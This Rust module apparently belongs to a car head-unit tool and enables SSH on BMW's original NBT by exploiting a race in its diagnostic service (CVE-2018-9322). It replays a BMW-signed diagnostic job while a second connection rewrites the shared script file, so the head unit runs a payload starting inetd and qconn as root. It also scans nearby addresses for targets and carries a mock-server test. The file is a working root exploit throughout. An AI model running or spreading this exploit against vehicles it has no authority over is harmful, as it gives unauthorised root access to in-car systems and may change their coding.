// SPDX-License-Identifier: MPL-2.0
//! Enable SSH on the original NBT over its own diagnostic service.
//!
//! The original NBT's `/opt/sys/bin/NbtDiagHuHighApp` implements
//! `DiagTunnelingJobS` (UDS RoutineControl `31 01 FD EE <stage>`):
//!
//! - `0x34` overwrites `/dev/shmem/tunneling`,
//! - `0x36` appends to it,
//! - `0x37` takes a signature, verifies it over the in-memory copy it just
//!   read, and later executes the path through the HouseKeeping root shell,
//! - `0x38` reads `/dev/shmem/output.txt`.
//!
//! The file is shared between concurrent jobs and has no lock between the
//! signature check and the path-based execution (CVE-2018-9322). A signed
//! diagnostic job plus a second connection rewriting `/dev/shmem/tunneling`
//! runs the rewritten shell script as root. This module starts the stock
//! `inetd` (SSH/telnet) and `qconn` until the next head unit restart.
//!
//! The signed job is BMW's `STEUERN_FIX_SDARS_TRANSPORTMODE_OFF` from the NBT
//! diagnostic database. The embedded 341-byte script and 132-byte signature
//! verify against the original NBT's 1024-bit RSA public key (`e = 3`). If the
//! race misses, the signed job may set `SDARS_TRANSPORT_MODE` to `0`.

use crate::{net, sweep};
use std::{
    net::{Ipv4Addr, SocketAddr},
    time::{Duration, Instant},
};
use tokio::{
    io::{AsyncReadExt, AsyncWriteExt},
    net::TcpStream,
    task::JoinSet,
};

/// The diagnostic service on the original NBT's `sta0`/`en5` interfaces.
pub const DIAG_PORT: u16 = 6801;
/// SSH's port after the unlock.
pub const SSH_PORT: u16 = 22;
/// HSFZ/UDS tester and head unit addresses used by the diagnostic jobs.
pub const TESTER: u8 = 0xF4;
pub const TARGET: u8 = 0x63;
/// The original NBT's link-local address on the ENET cable (`sta0`).
pub const ENET_ADDRESS: Ipv4Addr = Ipv4Addr::new(169, 254, 199, 99);
/// The original NBT's fixed address on a USB Ethernet adapter (`en5`).
pub const USB_ADDRESS: Ipv4Addr = Ipv4Addr::new(192, 168, 0, 1);

const ROUTINE: u16 = 0xFDEE;
const CTRL_DATA: u16 = 1;
const MAX_FRAME: usize = 16 * 1024 * 1024;
const STAGE_START: u8 = 0x34;
const STAGE_READ_FILE: u8 = 0x35;
const STAGE_APPEND: u8 = 0x36;
const STAGE_EXECUTE: u8 = 0x37;
const SCRIPT_CHUNK: usize = 200;
const CONNECT_TIMEOUT: Duration = Duration::from_secs(2);
const PROBE_TIMEOUT: Duration = Duration::from_secs(2);
const DIAG_HOLD: Duration = Duration::from_millis(100);
const RACE_WAIT: Duration = Duration::from_millis(20);
const ENABLE_TIMEOUT: Duration = Duration::from_secs(120);
const RETRY_DELAY: Duration = Duration::from_millis(100);

/// BMW-signed `STEUERN_FIX_SDARS_TRANSPORTMODE_OFF` script (341 bytes).
/// SHA-256: 01a209b4d368ba961bcc8417a24321debbba2cc363ad2f8c2e31010e4c81f8e6.
const SIGNED_SCRIPT: &[u8] = b"#/bin/ksh\necho login Diagnose > /dev/shmem/temp.scr\necho setk SDARS_TRANSPORT_MODE=0  >> /dev/shmem/temp.scr\necho store >> /dev/shmem/temp.scr\necho lastres CODING_RESULT_ >> /dev/shmem/temp.scr\necho logout  >> /dev/shmem/temp.scr\necho exit  >> /dev/shmem/temp.scr\nsysetshell --connect  <  /dev/shmem/temp.scr  > /dev/shmem/output.txt\nexit $?";

/// The job's 132-byte signature record: little-endian word count `0x20`, then
/// the 128-byte 1024-bit RSA signature.
const SIGNATURE: &[u8] = &[
    0x20, 0x00, 0x00, 0x00, 0x45, 0x5c, 0x6d, 0xc4, 0x23, 0x1b, 0x83, 0xb6, 0x36, 0xd8, 0x54, 0x77,
    0xa7, 0x1b, 0x54, 0xbd, 0x95, 0x89, 0x33, 0xd1, 0x3b, 0x78, 0xc8, 0xd0, 0x2b, 0x76, 0xa3, 0xfa,
    0x1c, 0xc5, 0xaa, 0xc0, 0xe5, 0xdd, 0x73, 0xf6, 0xea, 0xdc, 0x4a, 0x43, 0x64, 0x86, 0xdd, 0xeb,
    0x7f, 0xdf, 0xd5, 0xa8, 0xfe, 0xf7, 0x10, 0x3f, 0xb7, 0xb7, 0xb7, 0xa1, 0x88, 0x70, 0x45, 0x1d,
    0xec, 0x76, 0x99, 0x99, 0x36, 0x49, 0xf5, 0x29, 0x46, 0x70, 0x31, 0x66, 0x5b, 0x44, 0x6a, 0x49,
    0x8f, 0xfc, 0x8f, 0x33, 0x0f, 0x04, 0xc1, 0x72, 0x90, 0xcc, 0x19, 0xb1, 0x3b, 0x07, 0xde, 0x7f,
    0xce, 0xba, 0xea, 0x78, 0x01, 0xcc, 0xc9, 0x9c, 0xfe, 0xc6, 0x8a, 0xe7, 0xf5, 0x6f, 0x85, 0x02,
    0x1b, 0xf1, 0xe3, 0x24, 0x48, 0xfa, 0x61, 0x5e, 0x7c, 0x2e, 0xcb, 0x7f, 0x78, 0x1e, 0x65, 0x2e,
    0x29, 0x14, 0x54, 0x49,
];

/// What the successful race executes: start the stock root `inetd` (SSH and
/// telnet) and `qconn`. Nothing persistent is written.
const PAYLOAD: &[u8] = b"/bin/inetd >/dev/null 2>&1 &\n/bin/qconn >/dev/null 2>&1 &\n";

/// A head unit diagnostic endpoint that answered the read-only probe.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Target {
    pub ip: Ipv4Addr,
    /// SSH already accepts connections there; the race is not needed.
    pub ssh_open: bool,
}

fn hsfz_frame(src: u8, target: u8, uds: &[u8]) -> Vec<u8> {
    let mut frame = Vec::with_capacity(8 + uds.len());
    frame.extend_from_slice(&((uds.len() + 2) as u32).to_be_bytes());
    frame.extend_from_slice(&CTRL_DATA.to_be_bytes());
    frame.push(src);
    frame.push(target);
    frame.extend_from_slice(uds);
    frame
}

fn tunnel_request(stage: u8, data: &[u8]) -> Vec<u8> {
    let mut request = Vec::with_capacity(5 + data.len());
    request.extend_from_slice(&[0x31, 0x01, (ROUTINE >> 8) as u8, ROUTINE as u8, stage]);
    request.extend_from_slice(data);
    request
}

fn normal_frames() -> [Vec<u8>; 3] {
    [
        hsfz_frame(
            TESTER,
            TARGET,
            &tunnel_request(STAGE_START, &SIGNED_SCRIPT[..SCRIPT_CHUNK]),
        ),
        hsfz_frame(
            TESTER,
            TARGET,
            &tunnel_request(STAGE_APPEND, &SIGNED_SCRIPT[SCRIPT_CHUNK..]),
        ),
        hsfz_frame(TESTER, TARGET, &tunnel_request(STAGE_EXECUTE, SIGNATURE)),
    ]
}

fn race_frame() -> Vec<u8> {
    hsfz_frame(TESTER, TARGET, &tunnel_request(STAGE_START, PAYLOAD))
}

struct FrameStream {
    stream: TcpStream,
    buffer: Vec<u8>,
}

impl FrameStream {
    fn new(stream: TcpStream) -> Self {
        Self {
            stream,
            buffer: Vec::new(),
        }
    }

    async fn connect(ip: Ipv4Addr, port: u16, timeout: Duration) -> Result<Self, String> {
        let target = SocketAddr::from((ip, port));
        let stream = tokio::time::timeout(timeout, net::car_tcp(target))
            .await
            .map_err(|_| format!("no answer at {target}"))?
            .map_err(|error| format!("{target}: {error}"))?;
        let _ = stream.set_nodelay(true);
        Ok(Self::new(stream))
    }

    async fn write_frame(&mut self, frame: &[u8]) -> Result<(), String> {
        tokio::time::timeout(CONNECT_TIMEOUT, self.stream.write_all(frame))
            .await
            .map_err(|_| "sending to the head unit timed out".to_owned())?
            .map_err(|error| format!("sending to the head unit failed: {error}"))
    }

    async fn next_uds(&mut self) -> Result<Option<Vec<u8>>, String> {
        loop {
            if self.buffer.len() >= 6 {
                let length = u32::from_be_bytes(
                    self.buffer[..4]
                        .try_into()
                        .expect("frame header length checked"),
                ) as usize;
                if !(2..=MAX_FRAME).contains(&length) {
                    return Err("invalid HSFZ frame length".into());
                }
                let total = 6 + length;
                if self.buffer.len() >= total {
                    let ctrl = u16::from_be_bytes(
                        self.buffer[4..6]
                            .try_into()
                            .expect("frame header length checked"),
                    );
                    let body: Vec<u8> = self.buffer[6..total].to_vec();
                    self.buffer.drain(..total);
                    if ctrl != CTRL_DATA || body.len() < 2 {
                        continue;
                    }
                    return Ok(Some(body[2..].to_vec()));
                }
            }
            let mut chunk = [0u8; 4096];
            let read = self
                .stream
                .read(&mut chunk)
                .await
                .map_err(|error| format!("receiving from the head unit failed: {error}"))?;
            if read == 0 {
                return Ok(None);
            }
            self.buffer.extend_from_slice(&chunk[..read]);
        }
    }
}

fn is_original_nbt_response(payload: &[u8]) -> bool {
    payload.starts_with(&[0x71, 0x01, 0xFD, 0xEE]) || payload.starts_with(&[0x7F, 0x31, 0x10])
}

async fn port_open(ip: Ipv4Addr, port: u16, timeout: Duration) -> bool {
    matches!(
        tokio::time::timeout(timeout, net::car_tcp(SocketAddr::from((ip, port)))).await,
        Ok(Ok(_))
    )
}

async fn probe_candidate(ip: Ipv4Addr, diag_port: u16, ssh_port: u16) -> Result<Target, String> {
    let mut stream = FrameStream::connect(ip, diag_port, CONNECT_TIMEOUT).await?;
    stream
        .write_frame(&hsfz_frame(
            TESTER,
            TARGET,
            &tunnel_request(STAGE_READ_FILE, &[]),
        ))
        .await?;
    let response = tokio::time::timeout(PROBE_TIMEOUT, stream.next_uds())
        .await
        .map_err(|_| format!("{ip}:{diag_port} did not answer the diagnostic probe"))?
        .map_err(|error| format!("{ip}:{diag_port}: {error}"))?
        .ok_or_else(|| format!("{ip}:{diag_port} closed the diagnostic connection"))?;
    if !is_original_nbt_response(&response) {
        return Err(format!(
            "{ip}:{diag_port} did not answer as the original NBT diagnostic service"
        ));
    }
    Ok(Target {
        ip,
        ssh_open: port_open(ip, ssh_port, Duration::from_millis(250)).await,
    })
}

fn push_unique(list: &mut Vec<Ipv4Addr>, ip: Ipv4Addr) {
    if !ip.is_unspecified() && !ip.is_broadcast() && !ip.is_multicast() && !list.contains(&ip) {
        list.push(ip);
    }
}

async fn candidate_addresses(
    host_hint: &str,
    gateways: &[Ipv4Addr],
    diag_port: u16,
) -> Vec<Ipv4Addr> {
    let mut candidates = Vec::new();
    let hint = host_hint.parse::<Ipv4Addr>().ok();
    if let Some(ip) = hint {
        push_unique(&mut candidates, ip);
    }
    push_unique(&mut candidates, ENET_ADDRESS);
    push_unique(&mut candidates, USB_ADDRESS);
    let nearby = sweep::around(gateways, hint);
    if !nearby.is_empty() {
        for ip in sweep::scan(diag_port, &nearby).await {
            push_unique(&mut candidates, ip);
        }
    }
    candidates
}

async fn find_target_at(
    host_hint: &str,
    gateways: &[Ipv4Addr],
    diag_port: u16,
    ssh_port: u16,
) -> Result<Target, String> {
    let candidates = candidate_addresses(host_hint, gateways, diag_port).await;
    for ip in candidates {
        if let Ok(target) = probe_candidate(ip, diag_port, ssh_port).await {
            return Ok(target);
        }
    }
    Err(
        "No original NBT diagnostic service answered. Check the ENET cable or Wi-Fi adapter and \
         the ignition; the original NBT answers at 169.254.199.99 on the ENET cable. Set that \
         address, or the address a Wi-Fi adapter gave the head unit, under Connection settings. \
         Nothing was changed."
            .into(),
    )
}

/// Finds the original NBT's diagnostic service on port 6801: the configured
/// address, its fixed ENET/USB-Ethernet addresses, and addresses on networks a
/// vehicle gateway answered on. The probe is read-only (`FDEE 35`, READ_FILE).
pub async fn find_target(host_hint: &str, gateways: &[Ipv4Addr]) -> Result<Target, String> {
    find_target_at(host_hint, gateways, DIAG_PORT, SSH_PORT).await
}

async fn diag_worker(ip: Ipv4Addr, diag_port: u16) {
    let frames = normal_frames();
    loop {
        let Ok(mut stream) = FrameStream::connect(ip, diag_port, CONNECT_TIMEOUT).await else {
            tokio::time::sleep(RETRY_DELAY).await;
            continue;
        };
        let mut broken = false;
        while !broken {
            for frame in &frames {
                if stream.write_frame(frame).await.is_err() {
                    broken = true;
                    break;
                }
            }
            if broken {
                break;
            }
            // Hold while the signature check and the root shell start; read
            // the stage acknowledgements so the socket's receive buffer does
            // not fill up.
            let deadline = Instant::now() + DIAG_HOLD;
            loop {
                let Some(remaining) = deadline.checked_duration_since(Instant::now()) else {
                    break;
                };
                if remaining.is_zero() {
                    break;
                }
                match tokio::time::timeout(remaining, stream.next_uds()).await {
                    Ok(Ok(Some(_))) => {}
                    Ok(Ok(None)) | Ok(Err(_)) => {
                        broken = true;
                        break;
                    }
                    Err(_) => break,
                }
            }
        }
        tokio::time::sleep(RETRY_DELAY).await;
    }
}

async fn race_worker(ip: Ipv4Addr, diag_port: u16) {
    let frame = race_frame();
    loop {
        let Ok(mut stream) = FrameStream::connect(ip, diag_port, CONNECT_TIMEOUT).await else {
            tokio::time::sleep(RETRY_DELAY).await;
            continue;
        };
        loop {
            if stream.write_frame(&frame).await.is_err() {
                break;
            }
            match tokio::time::timeout(RACE_WAIT, stream.next_uds()).await {
                Ok(Ok(Some(_))) => {}
                Ok(Ok(None)) | Ok(Err(_)) => break,
                Err(_) => {}
            }
        }
        tokio::time::sleep(RETRY_DELAY).await;
    }
}

async fn enable_ssh_at(
    ip: Ipv4Addr,
    diag_port: u16,
    ssh_port: u16,
    timeout: Duration,
) -> Result<(), String> {
    let mut workers = JoinSet::new();
    workers.spawn(race_worker(ip, diag_port));
    workers.spawn(diag_worker(ip, diag_port));
    let deadline = Instant::now() + timeout;
    loop {
        if port_open(ip, ssh_port, Duration::from_millis(250)).await {
            workers.abort_all();
            return Ok(());
        }
        if Instant::now() >= deadline {
            workers.abort_all();
            return Err(format!(
                "The original NBT diagnostic service did not open SSH within {} seconds.",
                timeout.as_secs()
            ));
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

/// Runs the diagnostic race against `ip:6801` until SSH opens on port 22, or
/// 120 seconds pass. The stock signed job plus a concurrent rewrite of
/// `/dev/shmem/tunneling` starts `inetd` and `qconn` as root until restart.
pub async fn enable_ssh(ip: Ipv4Addr) -> Result<(), String> {
    enable_ssh_at(ip, DIAG_PORT, SSH_PORT, ENABLE_TIMEOUT).await
}

#[cfg(test)]
mod tests {
    use super::*;
    use sha2::{Digest, Sha256};
    use std::sync::{
        Arc, Mutex,
        atomic::{AtomicBool, Ordering},
    };
    use tokio::net::TcpListener;

    fn mock_response(src: u8, target: u8, uds: &[u8]) -> Vec<u8> {
        hsfz_frame(src, target, uds)
    }

    #[test]
    fn signed_job_frames_and_probe_are_exact() {
        assert_eq!(SIGNED_SCRIPT.len(), 341);
        assert_eq!(
            format!("{:x}", Sha256::digest(SIGNED_SCRIPT)),
            "01a209b4d368ba961bcc8417a24321debbba2cc363ad2f8c2e31010e4c81f8e6"
        );
        assert_eq!(SIGNATURE.len(), 132);
        assert_eq!(&SIGNATURE[..4], &[0x20, 0x00, 0x00, 0x00]);
        assert!(PAYLOAD.len() <= SCRIPT_CHUNK);
        assert!(SIGNED_SCRIPT.starts_with(b"#/bin/ksh\n"));
        assert!(SIGNED_SCRIPT.ends_with(b"exit $?"));
        assert!(is_original_nbt_response(&[0x7F, 0x31, 0x10]));
        assert!(is_original_nbt_response(&[0x71, 0x01, 0xFD, 0xEE, 0x35]));
        assert!(is_original_nbt_response(&[0x71, 0x01, 0xFD, 0xEE]));
        assert!(!is_original_nbt_response(&[0x7F, 0x31, 0x31]));
        assert!(!is_original_nbt_response(&[0x7F, 0x31, 0x12]));
        let frames = normal_frames();
        assert_eq!(frames[0].len(), 8 + 5 + 200);
        assert_eq!(frames[1].len(), 8 + 5 + 141);
        assert_eq!(frames[2].len(), 8 + 5 + 132);
        assert_eq!(&frames[0][8..13], &[0x31, 0x01, 0xFD, 0xEE, 0x34]);
        assert_eq!(&frames[2][8..13], &[0x31, 0x01, 0xFD, 0xEE, 0x37]);
        assert_eq!(race_frame().len(), 8 + 5 + PAYLOAD.len());
    }

    struct MockState {
        file: Mutex<Vec<u8>>,
        ssh_port: u16,
        ssh_opened: AtomicBool,
    }

    async fn mock_connection(stream: TcpStream, state: Arc<MockState>) {
        let mut stream = FrameStream::new(stream);
        while let Ok(Some(uds)) = stream.next_uds().await {
            if uds == tunnel_request(STAGE_READ_FILE, &[]) {
                let _ = stream
                    .write_frame(&mock_response(TARGET, TESTER, &[0x7F, 0x31, 0x10]))
                    .await;
            } else if uds.starts_with(&[0x31, 0x01, 0xFD, 0xEE, STAGE_START]) {
                *state.file.lock().unwrap() = uds[5..].to_vec();
                let _ = stream
                    .write_frame(&mock_response(
                        TARGET,
                        TESTER,
                        &[0x71, 0x01, 0xFD, 0xEE, STAGE_START],
                    ))
                    .await;
            } else if uds.starts_with(&[0x31, 0x01, 0xFD, 0xEE, STAGE_APPEND]) {
                state.file.lock().unwrap().extend_from_slice(&uds[5..]);
                let _ = stream
                    .write_frame(&mock_response(
                        TARGET,
                        TESTER,
                        &[0x71, 0x01, 0xFD, 0xEE, STAGE_APPEND],
                    ))
                    .await;
            } else if uds.starts_with(&[0x31, 0x01, 0xFD, 0xEE, STAGE_EXECUTE]) {
                let snapshot = state.file.lock().unwrap().clone();
                let signature = &uds[5..];
                if signature == SIGNATURE && snapshot == SIGNED_SCRIPT {
                    let state = Arc::clone(&state);
                    tokio::spawn(async move {
                        // The real handler verifies in memory and executes the
                        // path later, through the HouseKeeping shell worker.
                        tokio::time::sleep(Duration::from_millis(80)).await;
                        let current = state.file.lock().unwrap().clone();
                        if current == PAYLOAD && !state.ssh_opened.swap(true, Ordering::SeqCst) {
                            if let Ok(listener) =
                                TcpListener::bind((Ipv4Addr::LOCALHOST, state.ssh_port)).await
                            {
                                tokio::spawn(
                                    async move { while listener.accept().await.is_ok() {} },
                                );
                            }
                        }
                    });
                } else {
                    let _ = stream
                        .write_frame(&mock_response(TARGET, TESTER, &[0x7F, 0x31, 0x35]))
                        .await;
                }
            } else {
                let _ = stream
                    .write_frame(&mock_response(TARGET, TESTER, &[0x7F, 0x31, 0x11]))
                    .await;
            }
        }
    }

    #[tokio::test]
    async fn finds_the_mock_diagnostic_service_and_unlocks_ssh() {
        let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).await.unwrap();
        let diag_port = listener.local_addr().unwrap().port();
        let ssh_port = std::net::TcpListener::bind((Ipv4Addr::LOCALHOST, 0))
            .unwrap()
            .local_addr()
            .unwrap()
            .port();
        let state = Arc::new(MockState {
            file: Mutex::new(Vec::new()),
            ssh_port,
            ssh_opened: AtomicBool::new(false),
        });
        let server_state = Arc::clone(&state);
        let server = tokio::spawn(async move {
            while let Ok((stream, _)) = listener.accept().await {
                let state = Arc::clone(&server_state);
                tokio::spawn(mock_connection(stream, state));
            }
        });
        let target = find_target_at("127.0.0.1", &[], diag_port, ssh_port)
            .await
            .unwrap();
        assert_eq!(
            target,
            Target {
                ip: Ipv4Addr::LOCALHOST,
                ssh_open: false
            }
        );
        let result = tokio::time::timeout(
            Duration::from_secs(5),
            enable_ssh_at(target.ip, diag_port, ssh_port, Duration::from_secs(4)),
        )
        .await
        .expect("mock race timed out");
        assert!(result.is_ok(), "mock unlock failed: {result:?}");
        server.abort();
    }
}
